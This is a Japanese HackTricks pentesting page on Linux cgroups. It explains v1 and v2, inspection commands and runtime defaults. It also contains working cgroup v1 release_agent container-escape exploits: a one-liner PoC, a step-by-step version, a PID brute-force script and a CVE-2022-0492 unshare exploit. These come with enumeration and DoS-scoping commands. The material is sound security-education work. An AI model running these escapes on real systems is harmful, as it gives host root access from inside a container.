# cgroups

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

Linux の**コントロールグループ**は、プロセスをまとめて、アカウンティング、制限、優先順位付け、ポリシー適用を行うためのカーネル機構です。名前空間が主にリソースの見え方を分離するのに対し、cgroups は主に、プロセスの集合がそれらのリソースを**どれだけ**消費できるか、また場合によっては、**どの種類のリソース**とそもそも相互作用できるかを制御します。ユーザーが直接意識することがなくても、コンテナは常に cgroups に依存しています。これは、ほぼすべての最新ランタイムで、カーネルに「これらのプロセスはこのワークロードに属し、適用されるリソースルールはこれだ」と伝える方法が必要だからです。

そのため、コンテナエンジンは新しいコンテナを専用の cgroup サブツリーに配置します。プロセスツリーがそこに配置されると、ランタイムはメモリに上限を設け、PID 数を制限し、CPU 使用率に重み付けし、I/O を調整し、デバイスへのアクセスを制限できます。本番環境では、マルチテナントの安全性と基本的な運用衛生の両方に欠かせません。適切なリソース制御がないコンテナは、メモリを使い果たしたり、システムに大量のプロセスを発生させたり、CPU や I/O を独占したりして、ホストや隣接するワークロードを不安定にするおそれがあります。

セキュリティの観点から見ると、cgroups が重要な理由は2つあります。第一に、不適切なリソース制限や制限の欠如は、単純なサービス拒否攻撃を可能にします。第二に、特に古い**cgroup v1**環境では、一部の cgroup 機能が、コンテナ内から書き込み可能な場合に、歴史的に強力なコンテナ脱出の足掛かりとなってきました。

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 と v2

現在使われている cgroup モデルは大きく2種類あります。**cgroup v1**は複数のコントローラー階層を公開しており、古いエクスプロイトの解説では、そこで利用できる独特で、ときには過剰な権限を持つセマンティクスがしばしば取り上げられています。**cgroup v2**では、より統合された階層が導入され、一般に動作も整理されています。最新のディストリビューションでは cgroup v2 が選ばれる傾向が強まっていますが、v1 と v2 が混在する環境やレガシー環境も依然として存在するため、実システムを調査する際にはどちらのモデルも考慮する必要があります。

この違いが重要なのは、cgroup v1 の **`release_agent`** の悪用など、よく知られたコンテナ脱出事例の一部が、古い cgroup の挙動に特有のものだからです。ブログで cgroup のエクスプロイトを見つけ、それを cgroup v2 のみを使用する最新システムに無批判に適用する読者は、対象システムで実際に何が可能なのかを誤解するおそれがあります。

## <span class="translation-source-anchor" id="inspection"></span>確認

現在のシェルがどこに属しているかを手早く確認するには、次のコマンドを実行します。

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

`/proc/self/cgroup` ファイルには、現在のプロセスに関連付けられている cgroup パスが表示されます。最新の cgroup v2 ホストでは、統合されたエントリが表示されることがよくあります。古いホストやハイブリッドホストでは、複数の v1 コントローラーのパスが表示されることがあります。パスがわかったら、`/sys/fs/cgroup` 以下の対応するファイルを調べて、制限と現在の使用量を確認できます。

cgroup v2 ホストでは、次のコマンドが役立ちます:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

これらのファイルから、どのコントローラーが存在し、どのコントローラーが子 cgroup に委譲されているかが分かります。この委譲モデルは、rootless 環境や systemd 管理下の環境で重要です。ランタイムが制御できるのは、親階層から実際に委譲された cgroup 機能の範囲に限られる場合があるためです。

## <span class="translation-source-anchor" id="lab"></span>実習

実際に cgroup を確認する方法の一つは、メモリ制限付きコンテナを実行することです:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

PID 制限付きコンテナを試すこともできます:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

これらの例は、ランタイムのフラグとカーネルのファイルインターフェースの関係を理解するのに役立ちます。ランタイムが魔法のようにルールを適用しているわけではありません。関連する cgroup 設定を書き込み、その後、カーネルがプロセスツリーに対してルールを適用します。

## <span class="translation-source-anchor" id="runtime-の使用方法"></span><span class="translation-source-anchor" id="runtime-usage"></span>ランタイムでの利用

Docker、Podman、containerd、CRI-O はいずれも、通常の動作の一環として cgroup を利用します。違いは通常、cgroup を使うかどうかではなく、**どのようなデフォルトを選ぶか**、**systemd とどのように連携するか**、**rootless の委譲がどのように機能するか**、そして**設定のどの程度をエンジンレベルとオーケストレーションレベルのどちらで制御するか**にあります。

Kubernetes では、リソース要求と制限は最終的にノード上の cgroup 設定になります。Pod の YAML からカーネルによる適用に至るまでには、kubelet、CRI ランタイム、OCI ランタイムを経由しますが、最終的にルールを適用するカーネルの仕組みは、やはり cgroup です。Incus/LXC 環境でも cgroup は広く使われています。特に、システムコンテナではより豊かなプロセスツリーが公開され、運用面でも VM に近いことが期待される場合が多いためです。

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>設定ミスとブレイクアウト

cgroup に関する古典的なセキュリティ上の問題は、書き込み可能な**cgroup v1 の `release_agent`** の仕組みです。このモデルでは、攻撃者が適切な cgroup ファイルに書き込み、`notify_on_release`を有効にし、`release_agent`に保存されるパスを制御できると、cgroup が空になった際に、カーネルがホストの初期名前空間で攻撃者の指定したパスを実行する可能性があります。そのため、古い解説では cgroup コントローラーへの書き込み権限、マウントオプション、名前空間やケイパビリティの条件に大きな注意が払われています。

`release_agent`が利用できない場合でも、cgroup の設定ミスは依然として問題になります。デバイスへのアクセスを過度に許可すると、コンテナからホストデバイスにアクセスできるようになる場合があります。メモリ制限や PID 制限がないと、単純なコード実行がホストの DoS につながる可能性があります。rootless 環境での cgroup 委譲が不十分な場合も、実際にはランタイムが制限を適用できていないにもかかわらず、制限が存在すると防御側が思い込むおそれがあります。

### <span class="translation-source-anchor" id="release_agent-の背景"></span><span class="translation-source-anchor" id="release_agent-background"></span>`release_agent`の概要

`release_agent`の手法が適用されるのは**cgroup v1**のみです。基本的な仕組みは、cgroup 内の最後のプロセスが終了し、`notify_on_release=1`が設定されていると、カーネルが`release_agent`に保存されたパスのプログラムを実行するというものです。この実行は**ホストの初期名前空間**で行われるため、書き込み可能な`release_agent`がコンテナ脱出の手段になります。

この手法を機能させるには、攻撃者に通常、次のものが必要です。

- 書き込み可能な**cgroup v1**階層
- 子 cgroup を作成または使用する権限
- `notify_on_release`を設定する権限
- `release_agent`にパスを書き込む権限
- ホストから見て実行可能ファイルに解決されるパス

### <span class="translation-source-anchor" id="classic-poc"></span>従来の PoC

歴史的なワンライナー PoC は次のとおりです。<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

このPoCはペイロードのパスを`release_agent`に書き込み、cgroupの解放をトリガーし、その後ホスト上で生成された出力ファイルを読み戻します。

### <span class="translation-source-anchor" id="読みやすい手順"></span><span class="translation-source-anchor" id="readable-walk-through"></span>手順を追った解説

同じ仕組みを手順に分けると、より理解しやすくなります。<sup>[[1]](#references)</sup>

1. 書き込み可能な cgroup を作成して準備します。

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. コンテナのファイルシステムに対応するホスト側のパスを特定します。

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. ホスト側のパスから参照できるペイロードを配置します。

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. cgroup を空にして実行をトリガーします。

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

その結果、ホストの root 権限でホスト側においてペイロードが実行されます。実際のエクスプロイトでは、通常、ペイロードは証明用ファイルを書き込むか、リバースシェルを起動するか、ホストの状態を変更します。

### <span class="translation-source-anchor" id="procpidroot-を使用した-relative-path-variant"></span><span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>`/proc/<pid>/root`を使った相対パスの亜種

環境によっては、コンテナのファイルシステムへのホスト側のパスが分かりにくかったり、ストレージドライバーによって隠されていたりします。その場合、ペイロードのパスは`/proc/<pid>/root/...`を介して指定できます。ここで`<pid>`は、現在のコンテナ内のプロセスに属するホスト PID です。これが相対パスを総当たりする亜種の基礎です。<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

ここで重要なのは総当たりそのものではなく、パスの形式です。`/proc/<pid>/root/...`を使うと、直接のホスト側ストレージパスが事前に分からなくても、カーネルはホストの名前空間からコンテナのファイルシステム内のファイルを解決できます。

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>CVE-2022-0492の亜種

2022年、CVE-2022-0492により、cgroup v1 の`release_agent`への書き込み時に、**初期**ユーザー名前空間における`CAP_SYS_ADMIN`の確認が適切に行われていなかったことが明らかになりました。このため、脆弱なカーネルではこの手法をはるかに実行しやすくなりました。cgroup 階層をマウントできるコンテナプロセスは、ホストのユーザー名前空間ですでに特権を持っていなくても、`release_agent`に書き込めました。<sup>[[3]](#references)</sup>

最小限のエクスプロイト：

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

脆弱なカーネルでは、ホストがホストの root 権限で`/proc/self/exe`を実行します。

実際の悪用を試みる場合は、まず環境内で書き込み可能な cgroup v1 のパスや危険なデバイスアクセスが依然として公開されているか確認します：

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

`release_agent`が存在し、書き込み可能なら、すでにレガシーなコンテナ脱出が可能な状態です：

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

cgroup のパスから脱出できない場合、次に現実的な用途となるのは、多くの場合、サービス妨害や偵察です：

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

これらのコマンドを使えば、ワークロードに fork bomb を実行したり、メモリを大量消費したり、書き込み可能なレガシー cgroup インターフェースを悪用したりできる余地があるかどうかを素早く確認できます。

## <span class="translation-source-anchor" id="チェック"></span><span class="translation-source-anchor" id="checks"></span>確認項目

対象を調査する際、cgroup の確認は、どの cgroup モデルが使われているか、コンテナから書き込み可能なコントローラーパスが見えるか、また`release_agent`のような古い脱出手段がそもそも関係するかを把握するために行います。

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

注目すべき点：

- `mount | grep cgroup`の結果に**cgroup v1**が表示される場合、古いコンテナ脱出に関する解説がより参考になります。
- `release_agent`が存在し、アクセス可能なら、すぐに詳しく調査する価値があります。
- 見えている cgroup 階層が書き込み可能で、コンテナにも強力なケイパビリティがある場合は、環境をより慎重に調査する必要があります。

**cgroup v1**、書き込み可能なコントローラーのマウント、さらに強力なケイパビリティを持つコンテナ、または seccomp/AppArmor の保護が弱いコンテナが見つかった場合は、その組み合わせに注意深く対処する必要があります。cgroup は退屈なリソース管理の話題として扱われがちですが、歴史的には、コンテナ脱出の中でも特に示唆に富む一連の攻撃経路に関わってきました。「リソース制御」と「ホストへの影響」の境界は、想定されていたほど明確ではなかったからです。

## <span class="translation-source-anchor" id="runtime-defaults"></span>実行時のデフォルト設定

| ランタイム／プラットフォーム | デフォルトの状態 | デフォルトの動作 | よくある手動での弱体化 |
| --- | --- | --- | --- |
| Docker Engine | デフォルトで有効 | コンテナは自動的に cgroup に配置されます。フラグで設定しない限り、リソース制限は任意です | `--memory`、`--pids-limit`、`--cpus`、`--blkio-weight`、`--device`、`--privileged`を省略 |
| Podman | デフォルトで有効 | `--cgroups=enabled`がデフォルトです。cgroup名前空間のデフォルトはcgroupのバージョンによって異なります（cgroup v2では`private`、一部のcgroup v1環境では`host`）。 | `--cgroups=disabled`、`--cgroupns=host`、緩和されたデバイスアクセス、`--privileged` |
| Kubernetes | デフォルトでランタイムを通じて有効 | Podとコンテナはノードのランタイムによってcgroupに配置されます。きめ細かなリソース制御は`resources.requests` / `resources.limits`に依存します。 | リソース要求／制限の省略、特権付きデバイスアクセス、ホストレベルのランタイム設定ミス |
| containerd／CRI-O | デフォルトで有効 | cgroupは通常のライフサイクル管理の一部です | デバイス制御を緩和する、または書き込み可能なレガシーcgroup v1インターフェースを公開する、ランタイムの直接設定 |

重要な違いは、**cgroupの存在**は通常デフォルトである一方、**有用なリソース制約**は明示的に設定しない限り、しばしば任意であるという点です。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Dockerコンテナエスケープの理解](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [特権コンテナのエスケープ - Control Groups release_agent](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [cgroupに影響する新たなLinux脆弱性CVE-2022-0492：コンテナはエスケープできるのか？](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)

{{#include ../../../../banners/hacktricks-training.md}}
